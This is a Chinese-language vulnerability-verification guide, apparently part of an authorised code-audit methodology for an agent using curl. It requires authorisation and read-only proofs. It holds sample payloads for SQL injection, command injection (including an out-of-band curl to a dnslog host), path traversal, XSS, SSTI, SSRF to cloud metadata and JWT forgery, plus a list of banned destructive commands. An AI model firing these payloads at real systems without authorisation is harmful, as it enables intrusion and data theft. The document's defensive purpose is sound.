# 漏洞验证方法 (Verification)

仅在**用户提供测试地址且确认授权**后执行。本文件指导如何对审计发现进行实际验证、构造 PoC、记录请求/响应报文。

---

## 8.1 验证前置（强制）

1. **授权确认**：明确用户拥有目标的合法授权（自有系统 / 书面授权渗透 / CTF / 测试环境）。在报告开头写入授权声明与测试时间。
2. **范围界定**：记录允许的域名/IP/端口/路径白名单。**只对范围内目标发包**。
3. **环境记录**：目标 URL、IP、识别到的服务/版本、测试方所在网络。
4. **只读验证承诺**：不对目标业务库表、业务对象、配置文件等执行增删改；允许用只读查询、读文件、外带/DNSLog/HTTP 回连等方式证明危害。
5. **认证凭据准备**：凡涉及认证、越权、CSRF、业务流验证，先按 `8.2` 建立测试账号/凭据矩阵。

> 任何一次网络请求都视为"对外动作"，发包即留痕。先确认授权，再动手。

---

## 8.2 认证凭据处理规范（强制）

### 8.2.1 凭据矩阵

至少记录以下信息；没有的项写"不适用"或"未提供"，不要编造。

| 标识 | 角色/权限 | 资源归属 | 凭据类型 | 用途 |
|------|-----------|----------|----------|------|
| User A | 低权/普通用户 | A 自有资源 ID 列表 | Cookie / Bearer Token / API Key | 攻击者身份 |
| User B | 普通用户/资源所有者 | B 自有资源 ID 列表 | Cookie / Bearer Token / API Key | 被越权访问对象 |
| Admin | 管理员/高权用户 | 管理资源 | Cookie / Bearer Token | 垂直越权对照 |
| Anonymous | 未登录 | 无 | 无凭据 | 认证绕过对照 |

越权类验证必须同时明确：
- **A 的合法资源**：如 `orderId=1001` 属于 User A。
- **B 的目标资源**：如 `orderId=2001` 属于 User B。
- **攻击请求身份**：使用 User A 的 Cookie/Token 访问 User B 的资源。
- **基线请求**：User B 访问 B 资源应成功；User A 访问 A 资源应成功；User A 访问 B 资源若成功即疑似越权。

### 8.2.2 凭据收集与刷新

允许的凭据来源：
- 用户直接提供测试账号密码，由审计流程登录获取 Cookie/Token。
- 用户直接提供短期测试 Cookie、Bearer Token、API Key、CSRF Token。
- 用户提供抓包样例，审计者复用授权范围内的会话。

处理要求：
1. 登录、刷新 token、获取 CSRF token 的请求也要记录。
2. Token/Cookie 过期时，重新登录或刷新，并记录"凭据已刷新"，不要把过期导致的 401/403 误判为漏洞不存在。
3. 若接口同时要求 Cookie + `Authorization` + CSRF token，三者必须来自同一测试身份；不要混用 A 的 Cookie 与 B 的 CSRF token。
4. 若系统绑定设备、IP、租户、组织或环境，凭据矩阵中记录该前置条件。

### 8.2.3 多账号越权验证报文要求

水平越权报告至少给出三组请求/响应摘要：
1. **A 访问 A 资源（基线成功）**。
2. **B 访问 B 资源（基线成功）**。
3. **A 携带 A 的凭据访问 B 资源（攻击请求）**。

垂直越权报告至少给出两组请求/响应摘要：
1. **Admin/高权账号访问敏感接口（基线成功）**。
2. **User A/低权账号访问同一敏感接口（攻击请求）**。

如果只有 A/B 的 Cookie/Token，没有账号密码，也可以验证；报告中写明"凭据由用户提供，未掌握明文账号密码"。如果用户未提供足够账号或凭据，则只能标注"仅源码确认/无法运行时验证：缺少 A/B 测试凭据"。

---

## 8.3 通用验证流程

对每个"高/中置信度"漏洞：

1. 由源码确定**精确入口**（URL 路径 + 方法 + 参数名 + 必需的 header/cookie/鉴权）。
2. 构造**复现 PoC**：先发"正常请求"建立基线，再发"恶意请求"对比。
3. 用 **Bash 工具调用 `curl`** 发起请求（`-i` 显示响应头，`-v` 看交互，`-s` 静默，`--data` 传 body，`-H` 加头，`-b` 传 cookie，`--max-time` 限时）。
4. **完整记录**：发出的 HTTP 格式请求包 + 返回的 HTTP 格式返回包（请求行/状态行、关键请求头/响应头、body 关键片段）。请求包必须保留实际测试参数、payload、路径/query/body/form/json/multipart 字段，以及脱敏后的 token/cookie/CSRF/API key 等凭据字段。
5. 判定结论：成功利用 / 部分确认 / 无法复现；写明依据。
6. 失败时如实记录，并分析原因（有 WAF？参数过滤？鉴权拦截？路径不对？）。

### curl → HTTP 原始报文 对照
报告里两种都要给。例如：

HTTP 原始请求报文：
```
POST /api/login HTTP/1.1
Host: target.example.com
Content-Type: application/json
Content-Length: 41

{"username":"admin' or '1'='1","password":"x"}
```
等价 curl：
```bash
curl -i -s -X POST 'http://target.example.com/api/login' \
  -H 'Content-Type: application/json' \
  --data '{"username":"admin'"'"' or '"'"'1'"'"'='"'"'1","password":"x"}'
```

---

## 8.4 分类无损验证手法
### 只读验证总则（PoC / payload）

- **禁止**：`DROP`/`DELETE`/`UPDATE`/`INSERT`/`TRUNCATE`、写文件覆盖、改密/转账/改角色等**落库或改状态**的验证；破坏性系统命令（`rm`、`shutdown`、`mkfs` 等）。
- **允许**：用最小代价的**只读证据**证明漏洞成立——SQL 读库名/当前用户/版本/库元数据；路径遍历读 `hostname`/`win.ini` 等标志文件；SSRF/XXE/命令注入用受控回连或外带 token；反序列化/JNDI 用 DNSLog 等证明可达与执行链，不落地后门。
- 能用只读方式证实的，**不要**用写操作或深度拖库代替；响应/外带内容脱敏后再写入报告。
### SQL 注入
- **布尔盲注**：`?id=1 AND 1=1` vs `?id=1 AND 1=2`，对比响应差异。
- **延时盲注**：`?id=1 AND SLEEP(5)`（MySQL）/ `WAITFOR DELAY '0:0:5'`（MSSQL）/ `pg_sleep(5)`（PG），对比响应时间。
- **报错/联合读数（推荐）**：在确认注入点后，用报错或 `UNION SELECT` 读取**元数据**即可，例如：
  - MySQL：`database()`、`user()`（或 `current_user()`）、`version()`、`@@version_comment`
  - PostgreSQL：`current_database()`、`current_user`、`version()`
  - SQL Server：`DB_NAME()`、`SYSTEM_USER`、`@@VERSION`
  - 示例（MySQL 报错）：`extractvalue(1,concat(0x7e,database(),0x7e,user()))`
- **禁止**：`DROP`/`DELETE`/`UPDATE`/`INSERT`/`TRUNCATE` 及任何写表、改数据、写 shell 的 SQL；避免为“证明危害”而批量导出业务表全量数据。
- **文件相关（若语法支持且授权允许）**：仅只读证明，如 MySQL `LOAD_FILE()` 读无害标志路径；禁止 `INTO OUTFILE`/`INTO DUMPFILE` 写文件。

### 命令注入
- 无损命令：`;id`、`|whoami`、`&&hostname`、`` `id` ``、`$(id)`。
- 不出网时用延时：`;sleep 5`。
- 盲注用 **DNSLog/HTTP 回连**：`;curl http://<token>.dnslog.cn` 或 `;ping <token>.dnslog.cn`。

### 路径遍历 / 任意文件读取
- 读**非敏感**标志文件证明：`../../../../etc/hostname`、Windows `..\..\windows\win.ini`。
- 优先证明可读 `/etc/passwd` 之类**只读系统文件**即可，不读他人隐私/密钥内容并外传。

### 文件上传
- 上传**无害探针**（如内容为固定字符串的 `.jsp`/`.png`），访问验证落地路径与解析；能证明"可上传可解析"即止，**不留**可执行 webshell；若落地了探针文件，验证结束后在授权范围内**删除探针**（不修改其他业务文件）。

### SSRF
- 用**受控回连地址**（自有 HTTP/DNSLog）验证服务端发起请求。
- 先验证普通外联回连，再验证协议限制、跳转处理、内网/保留地址拦截是否生效；每一步只做最小探测。
- 测试 302 跳转时，受控服务器只跳转到授权范围内的回连地址或明确允许的测试地址；不要诱导目标访问未知第三方。
- 测试 DNS rebinding 时仅在授权测试域名下操作，并记录解析与回连证据；不扫描真实内网。
- 探测内网仅在授权范围内，且只做存活/端口探测，不深入利用内部服务。
- 云环境元数据（如 AWS `169.254.169.254`/`fd00:ec2::254`、GCP `metadata.google.internal`、Azure `169.254.169.254/metadata/instance`、阿里云 `100.100.100.200`、腾讯云 `metadata.tencentyun.com`/`169.254.0.23`）仅在授权下证明可达，不读取并外传真实凭证；优先用阻断/状态码差异或受控模拟 metadata 服务证明。
- 非 HTTP SSRF（Socket/Netty）只证明能连接受控 host/port，不进行端口爆破或协议交互。

### XXE
- 先用**外部实体回连**（OOB）证明解析：DTD 指向受控服务器观察回连。
- 文件读取用无害文件；盲 XXE 用 OOB 带出非敏感内容证明。

### XSS
- 反射型：提交 `"><svg onload=...>` 观察是否原样进入响应且未编码（看响应 body 与 `Content-Type`）。
- 存储型：提交后访问展示页确认持久化与执行上下文。
- 用**无害 payload**（`alert(document.domain)` 或仅 DOM 标记），不窃取真实 cookie。

### 表达式 / SSTI / NoSQL
- **表达式/SSTI**：先用算术探针确认执行上下文——SpEL `${7*7}`、OGNL `%{7*7}`、FreeMarker `${7*7}`、Thymeleaf 内联 `[[${7*7}]]`，返回 `49` 即证明表达式被执行；再用 `T(java.lang.System).getProperty("user.name")` 等**只读**调用证明危害，不执行破坏性命令。
- **NoSQL（MongoDB 等）**：在认证/查询参数注入 `{"$ne":null}`、`{"$gt":""}`、`$where` 等操作符，做**差异对照**（注入前后返回集变化、认证绕过与否），只读证明可操纵查询；不导出业务数据。
- 审计侧细节见 `01-injection.md` §1.5/§1.6/§1.7。

### 反序列化
- 见 `07`：优先 DNSLog/回连证明可执行，不落地、不反弹生产 shell。

### 认证/越权
- 越权：按 `8.2` 建立 A/B 凭据矩阵，用**两个测试账号或两组授权会话凭据**验证；以 A 的凭证访问 B 的资源 ID，看是否返回 B 数据。
- 认证绕过：构造缺失/伪造凭证请求，对比是否进入受保护资源。
- JWT：用源码中发现的弱密钥重签 / 改 `alg:none` / 算法混淆，验证服务端是否接受。

### CSRF / 重定向
- CSRF：构造跨站表单/请求，确认无 token 校验即生效（在测试账号上）。
- 开放重定向：`?redirect=https://受控域名` 观察 302 `Location`。

### API / 业务状态流 / 支付回调

- 先按 `00-methodology.md` §1.3 建立语义契约，记录主体、资源、权威字段、前置状态、预期转换、不变量、副作用、幂等和失败补偿；没有基线契约时，不做“请求成功即漏洞”的判断。
- API 授权优先做只读差异对照：A 访问 A、B 访问 B、A 访问 B；同时对比单条/批量、不同 API 版本、Content-Type 和查询/导出入口，确认不是解析差异或错误码假象。
- 对需要改变状态才能验证的业务逻辑，生产环境不做真实转账、退款、发货、改角色、发券或伪造回调。优先使用本地单元/集成测试、支付平台 sandbox、用户明确提供的隔离测试环境和一次性测试对象；不具备这些条件时保留“仅源码确认/需隔离环境验证”。
- 支付/webhook 验证优先在本地 verifier 或 sandbox 使用同一条已脱敏样例做变异对照：原始合法报文、签名错误、金额/币种/商户/订单替换、重复 event ID、乱序状态。记录每种输入应在**状态更新前**被拒绝还是幂等接受。
- 不向生产回调地址发送伪造支付通知，不使用真实用户订单做重放。源码层重点证明“原始报文 → 验签 → 交易绑定 → 条件状态更新/去重 → 副作用 → ACK”的执行顺序和事务边界。
- 多步业务若在隔离环境验证，逐步保存每次请求前后的状态摘要和副作用计数；重复/并发测试必须设置极小次数、使用自有一次性资源，并在报告说明清理/补偿结果。

---

## 8.5 工具与技巧
- `curl` 为主；需要原始/畸形报文时可用 `printf ... | nc host port`（注意仅授权目标）。
- DNSLog 平台用于盲打回连（dnslog.cn / ceye.io / interactsh 等），token 化避免串扰。
- 计时对比用 `curl -o /dev/null -s -w 'time_total=%{time_total}\n'`。
- 多步利用（先拿 token 再打）用变量串联，逐步记录每个请求/响应。
- 注意 `--max-time` 防止挂死；注意目标限流。

---

## 8.6 结论分级
每条验证给出明确结论之一：
- **已验证可利用**：附完整请求/响应证据。
- **部分确认**：行为异常但未完全利用（如确认注入点但未取数）。
- **仅源码确认**：未发包或目标不可达，标注原因，不得伪装成运行时已验证。
- **无法复现/疑似误报**：说明排查过程与结论。

---

## 8.7 记录规范（对接报告第 5 字段）
每条验证保存：
- 发出的 **HTTP 格式请求包**（请求行 + 头 + body），例如 `GET /path?param=value HTTP/1.1`、`Host`、`Authorization`、`Cookie`、`Content-Type`、请求 body。
- 返回的 **HTTP 格式返回包**（状态行 + 关键头 + body 关键片段，敏感数据脱敏），例如 `HTTP/1.1 200 OK`、`Content-Type`、`Set-Cookie`、错误信息/业务响应片段。
- **测试参数保留**：保留用于验证的 query 参数、form/json 字段、文件名、payload、资源 ID、回连 token、排序字段等；仅对密码、完整 token/cookie、验证码、个人敏感信息等 secret 值脱敏。
- **token/cookie 保留**：保留 `Authorization` / `Cookie` / `X-CSRF-Token` / `X-API-Key` 等头部名称、认证类型、身份占位符和 cookie 名称，例如 `Authorization: Bearer <USER_A_TOKEN_REDACTED>`、`Cookie: JSESSIONID=<USER_A_SESSION_REDACTED>; tenantId=1001`。
- 旁证（响应时间、DNSLog 截图/记录、差异对比）。
- 时间戳与所用账号/凭据矩阵（脱敏）；认证/越权类必须记录 A/B/Admin/Anonymous 身份、角色、资源归属和凭据类型。
